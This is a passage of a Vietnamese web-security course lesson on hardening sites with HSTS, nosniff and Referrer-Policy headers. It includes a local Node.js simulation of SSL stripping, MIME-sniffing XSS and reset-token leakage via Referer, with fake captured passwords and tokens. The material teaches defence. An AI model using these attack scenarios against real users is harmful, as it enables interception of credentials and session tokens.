  <span class="lc-body"><span class="lc-title">MITRE CWE-693: Protection Mechanism Failure</span><span class="lc-sub">Official weakness classification covering missing or disabled browser security headers in audits and pentest reports.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/advanced/best-practice-security.html" target="_blank" rel="noopener">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Express Official Docs — Security Best Practices</span><span class="lc-sub">Official Express guide covering Helmet, disabling X-Powered-By, trust proxy, and production hardening.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/servlet/exploits/headers.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference — Security HTTP Response Headers</span><span class="lc-sub">Official Spring Security 6 guide to built-in default headers, HSTS, Referrer-Policy, and custom static header writers.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-5-5-lab" target="_blank" rel="noopener">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 5.5 — 🧪 Chapter 5 Lab + Project Milestone 5</span><span class="lc-sub">Put CSRF, CORS, Clickjacking, and Security Headers together in a full hands-on lab and harden your capstone project.</span></span>
</a>
<a class="link-card" href="/courses/nginx" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Further reading: Nginx course</span><span class="lc-sub">Master reverse-proxy TLS termination, add_header inheritance snippets, and production VPS deployment.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 5 · Bài 5.4 · CSRF, CORS và clickjacking</span>
<h2>Một phong bì HTTP, sáu tấm khiên sẵn trong trình duyệt — Checklist header bảo mật chuẩn production</h2>
<p class="lead">Xuyên suốt Chương 5, bạn đã thấy chỉ cần thiếu một dòng header phản hồi là người dùng lộ sơ hở ra sao: chống CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>), cấu hình CORS chặt chẽ (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>), và chặn nhúng khung Clickjacking (<a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Bài 5.3</a>) — nối tiếp CSP ở <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>. Giờ là lúc hoàn thiện trọn bộ áo giáp trình duyệt. Mọi trình duyệt hiện đại đều đã tích hợp sẵn nhiều "công tắc bảo vệ" cực mạnh, nhưng chúng mặc định <strong>tắt hoặc nới lỏng</strong> cho tới khi server của bạn bật lên bằng <strong>HTTP response header</strong> (<em>tiêu đề phản hồi HTTP</em>) — nhóm lỗi nằm thẳng ở <strong>OWASP Top 10:2025</strong> mục <strong>A02:2025 Security Misconfiguration</strong> (<em>cấu hình bảo mật sai</em>, trước là <strong>A05:2021</strong>) và <strong>A04:2025 Cryptographic Failures</strong> (<em>lỗi mật mã/đường truyền</em>, trước là <strong>A02:2021</strong>), cùng mã điểm yếu <strong>CWE-693</strong> (<em>không kích hoạt cơ chế bảo vệ sẵn có</em>) và <strong>CWE-319</strong> (<em>truyền thông tin nhạy cảm dạng bản rõ</em>). Trong bài này, bạn sẽ thấy tận mắt 3 đòn tấn công khi thiếu header, làm chủ <code>Strict-Transport-Security</code> (HSTS), <code>X-Content-Type-Options: nosniff</code>, <code>Referrer-Policy</code> cùng trọn bộ checklist chuẩn production, cấu hình trên Express/Helmet, Next.js, Nginx lẫn Spring Boot, tự tay kiểm chứng từng tuyến bằng lệnh <code>curl</code> và khoá chặt bằng 7 test hồi quy tự động.</p>

<div class="callout warn"><strong>Luật đạo đức đặt lên hàng đầu:</strong> mọi kịch bản mô phỏng tấn công, bộ chấm điểm header và server HTTP cục bộ trong bài này chỉ chạy trên chính máy của bạn (script Node.js trong RAM hoặc <code>127.0.0.1</code>). Tuyệt đối không chạy công cụ quét tự động hay thử hạ cấp HTTPS lên website của người khác, cổng thông tin trường hay hệ thống thật khi chưa có sự đồng ý bằng văn bản.</div>

<h3>1. Vì sao HTTP response header là "tấm áo giáp rẻ nhất" của web — và 3 đòn tấn công khi thiếu nó</h3>
<p>Hãy hình dung mỗi phản hồi HTTP giống như một bưu kiện niêm phong rời kho của server gửi tới trình duyệt người dùng. Phần <strong>body</strong> (<em>thân phản hồi</em>) là món đồ bên trong hộp (HTML, JSON, ảnh). Còn <strong>HTTP response header</strong> là những con dấu hướng dẫn dán nổi bên ngoài vỏ hộp: <em>"Bắt buộc chở bằng xe bọc thép (HTTPS)"</em>, <em>"Tin đúng nhãn ngoài lọ, cấm tự mở ra nếm thử đoán bừa"</em>, và <em>"Khi chuyển tiếp thư sang nơi khác, đừng ghi địa chỉ chi tiết phòng mật lên mặt phong bì"</em>. Bạn không cần tự viết lấy một dòng thuật toán mã hoá phức tạp nào — Chrome, Firefox, Edge, Safari đã xây sẵn hết các cơ chế đó. Việc của bạn chỉ là đóng đúng bộ dấu header lên phong bì!</p>
<p>Hãy xem 3 tình huống đời thật rất hay gặp ở đồ án SWP391, lúc đi thực tập OJT, hay khi bạn tự chạy web Docker + Nginx trên VPS:</p>
<ul>
  <li><strong>Ngồi quán cà phê hay Wi-Fi công cộng (Thiếu HSTS):</strong> Các trình duyệt hiện đại (từ Chrome 90 năm 2021, Firefox và Safari) nay đã mặc định thử <code>https://</code> trước khi bạn gõ tên miền trần như <code>labflow.vn</code>. Tuy nhiên, rủi ro HTTP bản rõ vẫn xảy ra khi sinh viên bấm vào một đường link hoặc bookmark <code>http://</code> cũ, gõ rõ <code>http://</code>, dùng trình duyệt/WebView di động đời cũ chưa có chế độ HTTPS-First, hoặc khi kẻ xấu trên Wi-Fi chặn gói bắt tay HTTPS đầu tiên khiến trình duyệt lặng lẽ lùi về <code>http://</code>. Dù Nginx của bạn đã đặt chuyển hướng <code>301</code> từ HTTP sang HTTPS, kẻ xấu ngồi chung Wi-Fi vẫn chặn được chính gói tin <code>http://</code> ĐẦU TIÊN đó, giữ nạn nhân ở HTTP bản rõ trong khi kẻ xấu tự mở HTTPS tới server thật — đọc sạch mật khẩu và cookie phiên. Đó là lý do <strong>HSTS vẫn bắt buộc phải có</strong>: nó ép trình duyệt đổi sang <code>https://</code> ngay trong máy trước khi gói tin ra mạng, chặn lùi ngầm về HTTP và xoá nút bấm vượt cảnh báo chứng chỉ lỗi.</li>
  <li><strong>Tính năng tải tệp đính kèm của người dùng (Thiếu <code>nosniff</code>):</strong> Trên app đặt phòng LabFlow hay hệ thống nộp bài, một người dùng tải lên tệp ghi chú <code>.txt</code> nhưng bên trong lại nhét thẻ HTML và <code>&lt;script&gt;</code>. Nếu endpoint hoặc kho lưu trữ cấu hình thiếu <code>Content-Type</code> (hoặc trả kiểu mơ hồ như <code>application/octet-stream</code> / <code>unknown/unknown</code>) mà không gửi <code>X-Content-Type-Options: nosniff</code> — hoặc trên trình duyệt đời cũ như IE cũ kể cả khi có <code>text/plain</code> — trình duyệt có thể "đoán" vài byte đầu thành HTML rồi chạy luôn JavaScript của kẻ xấu ngay dưới tên miền của bạn. Trên trình duyệt hiện đại, thiếu <code>nosniff</code> còn mở đường cho thẻ như <code>&lt;script src="/api/data.json"&gt;</code> chạy nội dung không phải JavaScript.</li>
  <li><strong>Đường link đặt lại mật khẩu hay callback OAuth (Thiếu hoặc đặt sai <code>Referrer-Policy</code>):</strong> Người dùng bấm link đặt lại mật khẩu <code>https://app.labflow.vn/reset-password?token=rst_live_99a8f2c1</code>. Ở trang đó có một đường link ra tài liệu bên ngoài — hoặc chỉ đơn giản là nhúng một tấm ảnh logo/thống kê từ máy chủ bên thứ ba. Nếu trình duyệt gửi nguyên địa chỉ đầy đủ trong header <code>Referer</code> (<em>nguồn trang trước</em>), file log truy cập của máy chủ bên ngoài bỗng chứa trọn mã token đặt lại mật khẩu của người dùng!</li>
</ul>
<p><strong>Nếu một lập trình viên hỏi: "Mình đã cài chứng chỉ SSL Let&#39;s Encrypt và cấu hình Nginx redirect <code>301</code> từ HTTP sang HTTPS rồi — sao còn cần HSTS làm gì?"</strong> Vì lệnh <code>301</code> chỉ chạy <em>SAU KHI</em> trình duyệt đã gửi gói tin HTTP không mã hoá bay ra mạng! Kẻ xấu đứng giữa trên mạng Wi-Fi chụp gọn gói HTTP đầu tiên đó trước khi Nginx của bạn kịp gửi câu trả lời <code>301</code>. Khi có <strong>HSTS</strong>, trình duyệt ghi nhớ luật đó ngay trong máy người dùng và tự đổi <code>http://</code> thành <code>https://</code> <em>trước khi bất kỳ gói tin mạng nào kịp rời khỏi laptop</em>.</p>

<h3>2. Thấy tận mắt trên máy bạn: SSL Stripping (bóc tách HTTPS), MIME Sniffing và rò token qua Referer</h3>
<p>Chạy ngay <strong>Demo 1</strong> (<code>chay/sec-5-4-header/01-tan-cong-thieu-header.mjs</code>) bằng Node.js thuần có sẵn trên máy (không cần cài gói npm nào, chạy hoàn toàn cục bộ trong RAM). Kịch bản mô phỏng này đi qua 3 tình huống lỗi cấu hình — bấm link <code>http://</code> khi chưa có HSTS, MIME sniffing khi thiếu/mơ hồ <code>Content-Type</code> (hoặc trên trình duyệt đời cũ) mà thiếu <code>nosniff</code>, và rò token dưới <code>Referrer-Policy: unsafe-url</code> — cùng cách từng header chặn đứng chúng:</p>
<pre><code class="language-bash">node chay/sec-5-4-header/01-tan-cong-thieu-header.mjs</code></pre>
<p>Đây là phần logic cốt lõi trong <code>01-tan-cong-thieu-header.mjs</code> mô phỏng chính xác cách trình duyệt xử lý bộ nhớ đệm HSTS, quyết định đoán kiểu MIME và cắt tỉa header <code>Referer</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-5-4-header/01-tan-cong-thieu-header.mjs (trích đoạn)</span>
function simulateTransportVisit({ url, browserHstsCache, attackerOnWifi }) {
  const parsed = new URL(url);
  const hstsEntry = browserHstsCache.get(parsed.hostname);
  const nowSec = 1_790_000_000;

  let actualProtocol = parsed.protocol;
  let upgradedByHsts = false;

  if (parsed.protocol === 'http:' &amp;&amp; hstsEntry &amp;&amp; hstsEntry.expiresAt &gt; nowSec) {
    actualProtocol = 'https:';
    upgradedByHsts = true;
  }

  if (actualProtocol === 'http:' &amp;&amp; attackerOnWifi) {
    return {
      upgradedByHsts,
      wireProtocol: 'http:',
      mitmIntercepted: true,
      leakedSecret: 'password=SinhVienFPT@2026 &amp; Cookie: sid=lab_sess_84a1',
    };
  }
  return { upgradedByHsts, wireProtocol: 'https:', mitmIntercepted: false, leakedSecret: null };
}

function simulateBrowserMimeDecision({ contentType, xContentTypeOptions, body, isLegacyBrowser = false }) {
  const nosniff = (xContentTypeOptions || '').toLowerCase().trim() === 'nosniff';
  const normalizedType = (contentType || '').toLowerCase().trim();
  const missingOrAmbiguous =
    normalizedType === '' ||
    normalizedType === 'application/octet-stream' ||
    normalizedType === 'unknown/unknown';
  const looksLikeHtmlScript = /&lt;script[&#92;s&gt;]/i.test(body);

  <span class="tok-comment">// Trình duyệt hiện đại chỉ đoán HTML khi Content-Type thiếu/mơ hồ;</span>
  <span class="tok-comment">// trình duyệt đời cũ (như IE cũ) từng đoán cả khi có text/plain.</span>
  const canSniff = missingOrAmbiguous || (isLegacyBrowser &amp;&amp; normalizedType.startsWith('text/plain'));
  if (!nosniff &amp;&amp; canSniff &amp;&amp; looksLikeHtmlScript) {
    return { effectiveType: 'text/html (sniffed!)', scriptExecuted: true };
  }
  return { effectiveType: contentType || 'application/octet-stream (no sniffing)', scriptExecuted: false };
}</code></pre>
<div class="out">=== DEMO 1: 3 RỦI RO THẬT KHI THIẾU SECURITY HEADERS (LABFLOW) ===

[1A] Bấm link/gõ http://app.labflow.vn/login trên Wi-Fi công cộng (CHƯA có HSTS):
     -&gt; Giao thức gửi ra mạng : http:
     -&gt; Kẻ xấu chặn SSL Strip : true
     -&gt; Dữ liệu bị đọc trộm   : password=SinhVienFPT@2026 &amp; Cookie: sid=lab_sess_84a1
[1B] Bấm lại link http://app.labflow.vn/login (SAU KHI trình duyệt đã lưu HSTS):
     -&gt; Trình duyệt tự nâng HTTPS trước khi ra mạng : true
     -&gt; Giao thức gửi ra mạng : https:
     -&gt; Kẻ xấu chặn SSL Strip : false

[2A] Tệp avatar-note.txt thiếu Content-Type (hoặc trình duyệt đời cũ) VÀ THIẾU nosniff:
     -&gt; Trình duyệt xử lý như : text/html (sniffed!)
     -&gt; Script XSS có chạy?   : true (mô phỏng khi thiếu Content-Type / trình duyệt cũ)
[2B] Cùng tệp đó nhưng CÓ Content-Type: text/plain; charset=utf-8 + nosniff:
     -&gt; Trình duyệt xử lý như : text/plain; charset=utf-8
     -&gt; Script XSS có chạy?   : false

[3A] Bấm link ngoài từ trang /reset-password với Referrer-Policy: unsafe-url:
     -&gt; Server ngoài thấy Referer : https://app.labflow.vn/reset-password?token=rst_live_99a8f2c1&amp;email=an@fpt.edu.vn
[3B] Với Referrer-Policy: strict-origin-when-cross-origin (chuẩn chung):
     -&gt; Server ngoài thấy Referer : https://app.labflow.vn/
[3C] Với Referrer-Policy: no-referrer (dành riêng cho trang chứa token):
     -&gt; Server ngoài thấy Referer : (không gửi Referer)</div>
<p>Đọc kỹ 3 cặp kết quả đối chiếu ở trên. Ở <strong>[1B]</strong>, trình duyệt không hề đẩy gói tin <code>http:</code> nào ra mạng — việc nâng cấp sang <code>https:</code> diễn ra ngay bên trong trình duyệt. Ở <strong>[2B]</strong>, trả rõ <code>Content-Type</code> kết hợp <code>X-Content-Type-Options: nosniff</code> chặn đứng việc đoán kiểu MIME. <em>Lưu ý chính xác cho <strong>[2A]</strong>:</em> Chrome, Firefox và Safari hiện đại sẽ <strong>không</strong> đoán một phản hồi đã khai báo rõ <code>Content-Type: text/plain; charset=utf-8</code> thành <code>text/html</code>; mục <code>[2A]</code> mô phỏng hành vi khi <code>Content-Type</code> bị thiếu/mơ hồ hoặc trên trình duyệt đời cũ (như IE cũ), còn trên trình duyệt mới <code>nosniff</code> còn trực tiếp chặn thẻ <code>&lt;script&gt;</code>/<code>&lt;link&gt;</code> chạy các phản hồi không phải JS/CSS (xem ví dụ ở Mục 3). Và ở <strong>[3B]</strong>, <strong>[3C]</strong>, mã bí mật <code>rst_live_99a8f2c1</code> bị cắt sạch trước khi request chạm tới máy chủ <code>partner-docs.example</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — HSTS gửi qua HTTP thuần bị trình duyệt bỏ qua, nhưng nếu dev chạy HTTPS trên <code>localhost</code> mà gửi HSTS thì mọi cổng <code>localhost:*</code> đều bị ép HTTPS!</strong> Theo chuẩn RFC 6797, trình duyệt BẮT BUỘC lờ đi mọi header <code>Strict-Transport-Security</code> nhận qua HTTP không mã hoá (hoặc qua HTTPS có chứng chỉ lỗi) — nếu không, kẻ xấu trên Wi-Fi có thể bịa HSTS giả để khoá truy cập của người dùng. Vậy vì sao vẫn không nên bật HSTS ở môi trường dev? Vì <strong>HSTS gắn theo tên máy chủ (host) chứ không gắn theo cổng (port)</strong>: nếu bạn từng chạy một dự án dev HTTPS cục bộ (ví dụ <code>https://localhost:8443</code> dùng chứng chỉ dev tin cậy) có gửi HSTS, trình duyệt sẽ lưu HSTS cho cả host <code>localhost</code> và ép <em>mọi</em> dự án <code>http://localhost:3000</code> hay <code>http://localhost:5173</code> khác chuyển sang HTTPS, làm bạn tự khoá mình khỏi các server HTTP cục bộ! Do đó chỉ bật HSTS khi <code>NODE_ENV=production</code> (trên HTTPS hợp lệ).</p></div>

<h3>3. Mổ xẻ 3 trụ cột trong đề cương: HSTS, X-Content-Type-Options: nosniff và Referrer-Policy</h3>

<h4>Trụ cột 1 — Strict-Transport-Security (HSTS — Ép truyền tải bảo mật nghiêm ngặt, RFC 6797)</h4>
<p>Cú pháp HSTS nhìn rất gọn, nhưng mỗi chỉ thị đều có sức nặng vận hành rất lớn:</p>
<pre><code class="language-http">Strict-Transport-Security: max-age=31536000; includeSubDomains; preload</code></pre>
<ul>
  <li><code>max-age=31536000</code>: dặn trình duyệt ép dùng HTTPS suốt <strong>31.536.000 giây</strong> (tròn 1 năm). Mỗi lần người dùng ghé lại qua HTTPS hợp lệ, đồng hồ đếm ngược này lại được làm mới.</li>
  <li><code>includeSubDomains</code> (<em>bao gồm mọi tên miền phụ</em>): áp luật chỉ-HTTPS cho <em>tất cả</em> subdomain bên dưới (<code>api.labflow.vn</code>, <code>admin.labflow.vn</code>, <code>staging.labflow.vn</code>, <code>mail.labflow.vn</code>).</li>
  <li><code>preload</code> (<em>nạp sẵn vào trình duyệt</em>): báo ý định đăng ký tên miền vào <strong>HSTS Preload List</strong> (<em>danh sách HSTS biên dịch sẵn trong Chrome, Firefox, Edge, Safari</em>) để ngay cả <em>lần ghé đầu tiên</em> của người dùng — lấp kín khe hở <strong>TOFU</strong> (<em>Trust On First Use — tin tưởng ở lần đầu</em>) — trình duyệt đã ép HTTPS luôn mà không gửi gói HTTP nào. (Lưu ý: chỉ viết thêm chữ <code>preload</code> trong header chưa tự động đưa web bạn vào danh sách; bạn phải nộp tên miền lên <code>hstspreload.org</code> và thoả đủ điều kiện gồm <code>max-age</code> tối thiểu 1 năm — MDN khuyến nghị 2 năm, <code>63072000</code> — có <code>includeSubDomains</code>, có <code>preload</code>, và có chuyển hướng HTTP sang HTTPS. Muốn xem sâu cơ chế bắt tay TLS bên dưới, bạn có thể đọc thêm ở khoá <a href="/courses/networking-for-developers">Networking for Developers</a>.)</li>
</ul>
<p>Ngoài việc tự đổi <code>http://</code> thành <code>https://</code>, HSTS còn bật thêm chốt khoá thứ hai rất đáng giá: nếu kẻ xấu trên Wi-Fi giả mạo chứng chỉ TLS tự ký, trình duyệt sẽ <strong>xoá hẳn nút "Nâng cao -&gt; Vẫn tiếp tục truy cập"</strong> — người dùng không thể lỡ tay bấm liều vượt qua cảnh báo chứng chỉ được nữa.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-4-header-a1.webp" alt="So sánh tấn công SSL stripping trên Wi-Fi công cộng khi chưa có HSTS với cơ chế bảo vệ HSTS: trình duyệt tự nâng cấp yêu cầu lên đường hầm HTTPS mã hoá ngay trước khi gói tin rời khỏi máy tính."></p>
<p><em>Hình trên:</em> Khi chưa có HSTS (trái), kẻ xấu trên Wi-Fi chặn gói HTTP đầu tiên và giữ nạn nhân ở kênh không mã hoá để đọc trộm mật khẩu. Khi đã có HSTS (phải), trình duyệt tự bọc đường hầm HTTPS ngay từ trong máy trước khi gói tin ra mạng, đẩy bật kẻ đứng giữa ra ngoài.</p>

<p><strong>Lộ trình 4 bước bật HSTS an toàn</strong> — làm đúng thứ tự này để không bao giờ tự khoá chết một subdomain nội bộ chỉ chạy HTTP:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Thử nghiệm 5 phút (max-age=300)</span><span class="lz-d">Bật <code>Strict-Transport-Security: max-age=300</code> (chưa bật <code>includeSubDomains</code>). Kiểm tra chứng chỉ TLS và redirect HTTPS chạy êm. Nếu có sự cố, khoá tự hết sau 5 phút.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Rà soát toàn bộ subdomain</span><span class="lz-d">Kiểm tra danh sách bản ghi DNS (<code>staging.*</code>, <code>docs.*</code>, <code>dev.*</code>, <code>mail.*</code>). Đảm bảo <strong>toàn bộ</strong> subdomain đều có HTTPS hợp lệ trước khi thêm <code>includeSubDomains</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Tăng lên 1 tuần rồi 1 năm</span><span class="lz-d">Nâng lên <code>max-age=604800; includeSubDomains</code> (1 tuần), theo dõi log xem có dịch vụ nào gãy không, sau đó mới chốt <code>max-age=31536000; includeSubDomains</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Chỉ preload khi chắc chắn vĩnh viễn</span><span class="lz-d">Chỉ thêm <code>; preload</code> và đăng ký vào HSTS Preload List khi bạn cam kết cả họ tên miền chạy HTTPS mãi mãi.</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Bật ngay <code>max-age=31536000; includeSubDomains; preload</code> từ ngày đầu tiên.</strong> Nếu bạn còn bỏ quên một subdomain như <code>old-demo.labflow.vn</code> đang chạy HTTP thường, chỉ một dòng <code>includeSubDomains</code> sẽ làm trình duyệt của mọi người dùng CHẶN CỨNG không vào được trang đó suốt 1 năm! Tệ hơn nữa, nếu bạn lỡ nộp vào HSTS Preload List rồi mới muốn rút ra, quá trình gỡ mất nhiều tháng vì danh sách này được biên dịch thẳng vào bản phát hành trình duyệt. Luôn tăng <code>max-age</code> theo giai đoạn — và nhớ lệnh "quay đầu khẩn cấp" cho tên miền chưa preload là gửi <code>Strict-Transport-Security: max-age=0</code> qua HTTPS hợp lệ.</p></div>

<h4>Trụ cột 2 — X-Content-Type-Options: nosniff (Cấm đoán bừa kiểu tệp)</h4>
<p><strong>MIME sniffing</strong> (<em>đoán kiểu nội dung theo byte</em>) là hành vi trình duyệt tự đọc vài byte đầu của phản hồi rồi "đoán" định dạng khi header <code>Content-Type</code> bị thiếu hoặc mơ hồ (và trong lịch sử, các trình duyệt đời cũ như IE cũ thậm chí còn đoán ngược cả <code>text/plain</code>). Nghe có vẻ tiện — cho tới khi kẻ xấu tải lên tệp <code>report.txt</code> hoặc một <strong>polyglot file</strong> (<em>tệp lai</em> — phần đầu giống ảnh/văn bản nhưng ruột lại nhúng HTML/JavaScript) lên một endpoint bỏ sót hoặc gắn sai <code>Content-Type</code>, biến tính năng upload thành lỗ hổng Stored XSS!</p>
<p>Header <code>X-Content-Type-Options: nosniff</code> chỉ nhận duy nhất một giá trị là <code>nosniff</code> và kích hoạt 2 quy tắc cứng trên mọi trình duyệt hiện đại: (1) tuyệt đối không tự đoán kiểu MIME khác với <code>Content-Type</code> server khai báo; (2) chặn thẻ <code>&lt;script&gt;</code> nếu phản hồi không mang kiểu MIME JavaScript, và chặn thẻ <code>&lt;link rel="stylesheet"&gt;</code> nếu phản hồi không phải <code>text/css</code>. <strong>Ví dụ cụ thể trên Chrome/Firefox hiện đại:</strong> giả sử kẻ xấu chèn được thẻ <code>&lt;script src="/api/data.json"&gt;&lt;/script&gt;</code> (hoặc <code>&lt;script src="/uploads/avatar-note.txt"&gt;&lt;/script&gt;</code>) trỏ tới một endpoint trả dữ liệu chứa cú pháp JS hợp lệ. Nếu thiếu <code>nosniff</code>, trình duyệt vẫn có thể thử chạy nội dung đó như JavaScript; còn <em>khi có</em> <code>nosniff</code>, trình duyệt thấy <code>Content-Type: application/json</code> (không phải MIME JavaScript) nên từ chối thực thi ngay lập tức! <strong>Lưu ý sống còn — lớp dự phòng bổ trợ chứ không phải chốt chặn duy nhất:</strong> với tệp người dùng upload, bản thân việc hạ <code>Content-Type</code> về <code>application/octet-stream</code> kèm <code>Content-Disposition: attachment</code> đã khiến trình duyệt hiện đại tải tệp xuống thay vì render, nên <code>nosniff</code> đóng vai trò <strong>lớp dự phòng bổ trợ</strong> (chống tình huống thiếu/mơ hồ <code>Content-Type</code>, trình duyệt cũ, và chặn nhúng chéo qua <code>&lt;script&gt;</code>/<code>&lt;link&gt;</code>). Đừng tưởng chỉ bật <code>nosniff</code> là đủ: nếu server vô ý trả <code>Content-Type: text/html</code> cho tệp HTML/SVG người dùng upload, <code>nosniff</code> vẫn ngoan ngoãn nghe lời server và chạy nó như HTML! (Phần kiểm chữ ký byte đầu — <em>magic bytes</em> — và lưu trữ tệp upload an toàn trên R2/S3 sẽ được học kỹ ở <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>.)</p>

<h4>Trụ cột 3 — Referrer-Policy (Chính sách kiểm soát nguồn trang trước)</h4>
<p>Một chi tiết lịch sử rất hay bị hỏi mẹo: tên header trong HTTP request bị gõ thiếu một chữ <code>r</code> là <code>Referer</code> (lỗi chính tả từ chuẩn HTTP/1.0 năm 1996 và giữ nguyên tới tận nay để không làm hỏng web cũ), còn tên header chính sách phản hồi đời mới được viết đúng chính tả là <code>Referrer-Policy</code> (đủ 2 chữ <code>r</code>). Mỗi lần người dùng bấm link, gửi form, hay trang của bạn tải ảnh/script từ tên miền ngoài, trình duyệt sẽ dựa vào <code>Referrer-Policy</code> để quyết định gắn gì vào <code>Referer</code>:</p>
<table>
  <thead>
    <tr>
      <th>Giá trị <code>Referrer-Policy</code></th>
      <th>Cùng nguồn gốc (HTTPS -&gt; HTTPS)</th>
      <th>Khác nguồn gốc (HTTPS -&gt; HTTPS)</th>
      <th>Hạ cấp giao thức (HTTPS -&gt; HTTP)</th>
      <th>Khi nào nên dùng</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>no-referrer</code></td>
      <td>Không gửi gì</td>
      <td>Không gửi gì</td>
      <td>Không gửi gì</td>
      <td><strong>Tốt nhất cho trang nhạy cảm</strong> (đặt lại mật khẩu, link mời bí mật, trang admin, hồ sơ sinh viên/bệnh án)</td>
    </tr>
    <tr>
      <td><code>strict-origin-when-cross-origin</code></td>
      <td>Đủ URL (origin + path + query)</td>
      <td><strong>Chỉ gửi origin</strong> (<code>https://app.labflow.vn/</code>)</td>
      <td>Không gửi gì</td>
      <td><strong>Khuyến nghị mặc định</strong> cho đa số web app: giữ thống kê/kiểm tra cùng site hoạt động trong khi cắt sạch đường dẫn và token query khi ra ngoài</td>
    </tr>
    <tr>
      <td><code>same-origin</code></td>
      <td>Đủ URL</td>
      <td>Không gửi gì</td>
      <td>Không gửi gì</td>
      <td>Rất hợp cho hệ thống nội bộ / SaaS kín muốn trang ngoài thậm chí không biết tên miền của bạn</td>
    </tr>
    <tr>
      <td><code>strict-origin</code></td>
      <td>Chỉ gửi origin</td>
      <td>Chỉ gửi origin</td>
      <td>Không gửi gì</td>
      <td>Khi chỉ muốn báo tên nguồn gốc ở mọi nơi mà không bao giờ lộ đường dẫn con</td>
    </tr>
    <tr>
      <td><code>unsafe-url</code></td>
      <td>Đủ URL</td>
      <td><strong>Đủ URL (lộ sạch path &amp; query!)</strong></td>
      <td><strong>Đủ URL qua HTTP bản rõ!</strong></td>
      <td><strong>TUYỆT ĐỐI KHÔNG DÙNG</strong> — làm lộ token, mã người dùng và đường dẫn mật cho bên thứ ba lẫn kẻ nghe lén Wi-Fi</td>
    </tr>
  </tbody>
</table>
<p><strong>Nguyên tắc thiết kế đi cặp với <code>Referrer-Policy</code>:</strong> ngay từ đầu đừng đặt bí mật (session ID, khoá API, token đặt lại mật khẩu) trên chuỗi query của URL nếu tránh được — vì URL còn rơi vào lịch sử trình duyệt, access log của server và log của reverse proxy (<em>máy chủ trung gian đứng trước ứng dụng</em>). Khi buộc phải có link xác thực qua email, hãy đọc token xong chuyển hướng ngay sang URL sạch, ĐỒNG THỜI đặt <code>Referrer-Policy: no-referrer</code> cho tuyến đó. Ngoài ra, dù các trình duyệt hiện đại đã chuyển mặc định sang <code>strict-origin-when-cross-origin</code>, server của bạn vẫn nên gửi rõ header <code>Referrer-Policy</code> để đồng nhất trên trình duyệt cũ lẫn WebView di động, siết chặt hơn thành <code>no-referrer</code> ở tuyến nhạy cảm và vượt qua các bộ quét bảo mật tự động.</p>
<p><strong>Đặt <code>Referrer-Policy</code> ở cấp thẻ HTML (khi không sửa được header server, hoặc cho từng link ra ngoài):</strong> Nếu bạn deploy trang tĩnh trên host khó chỉnh HTTP header, hãy đặt chính sách toàn trang trong thẻ <code>&lt;head&gt;</code> bằng <code>&lt;meta name="referrer" content="strict-origin-when-cross-origin"&gt;</code> (hoặc <code>content="no-referrer"</code> trên trang nhạy cảm). Với từng đường link ra ngoài hoặc ảnh nhúng riêng lẻ, bạn có thể ghi đè ngay trên thẻ bằng <code>&lt;a href=&quot;https://partner-docs.example/guide&quot; target=&quot;_blank&quot; rel=&quot;noopener noreferrer&quot;&gt;</code> (<code>rel="noreferrer"</code> cắt hẳn header <code>Referer</code> và bao hàm luôn <code>noopener</code>) hoặc <code>&lt;img src="https://cdn.example/logo.png" referrerpolicy="no-referrer"&gt;</code>. Tuy vậy, vẫn nên giữ HTTP header <code>Referrer-Policy</code> làm lớp nền chính để phủ cả các phản hồi chuyển hướng và phi-HTML.</p>

<h3>4. Hoàn thiện Checklist header bảo mật chuẩn production (và những header ĐÃ LỖI THỜI cần tránh)</h3>
<p>Ngoài 3 trụ cột trong đề cương khung, một kỹ sư backend đi làm cần cầm trên tay trọn bộ checklist hoàn chỉnh — gom cả những header đã học ở bài trước (để thấy bức tranh ghép khớp với nhau) lẫn những header cũ kỹ cần tránh chép lại từ các bài blog lỗi thời:</p>

<table>
  <thead>
    <tr>
      <th>Header</th>
      <th>Giá trị chuẩn production khuyến nghị</th>
      <th>Chặn rủi ro gì / vì sao cần</th>
      <th>Học kỹ ở bài</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>Strict-Transport-Security</code></td>
      <td><code>max-age=31536000; includeSubDomains</code> (tăng dần theo 4 bước; chỉ thêm <code>; preload</code> khi chắc chắn vĩnh viễn)</td>
      <td>Chặn SSL stripping / hạ cấp HTTP và khoá nút bấm vượt cảnh báo chứng chỉ TLS</td>
      <td><strong>Bài này</strong></td>
    </tr>
    <tr>
      <td><code>X-Content-Type-Options</code></td>
      <td><code>nosniff</code></td>
      <td>Chặn MIME sniffing XSS trên tệp upload, văn bản thuần và JSON API</td>
      <td><strong>Bài này</strong></td>
    </tr>
    <tr>
      <td><code>Referrer-Policy</code></td>
      <td><code>strict-origin-when-cross-origin</code> (hoặc <code>no-referrer</code> ở tuyến chứa token/admin)</td>
      <td>Ngăn rò đường dẫn nội bộ, ID sinh viên và token trên query string sang trang ngoài</td>
      <td><strong>Bài này</strong></td>
    </tr>
    <tr>
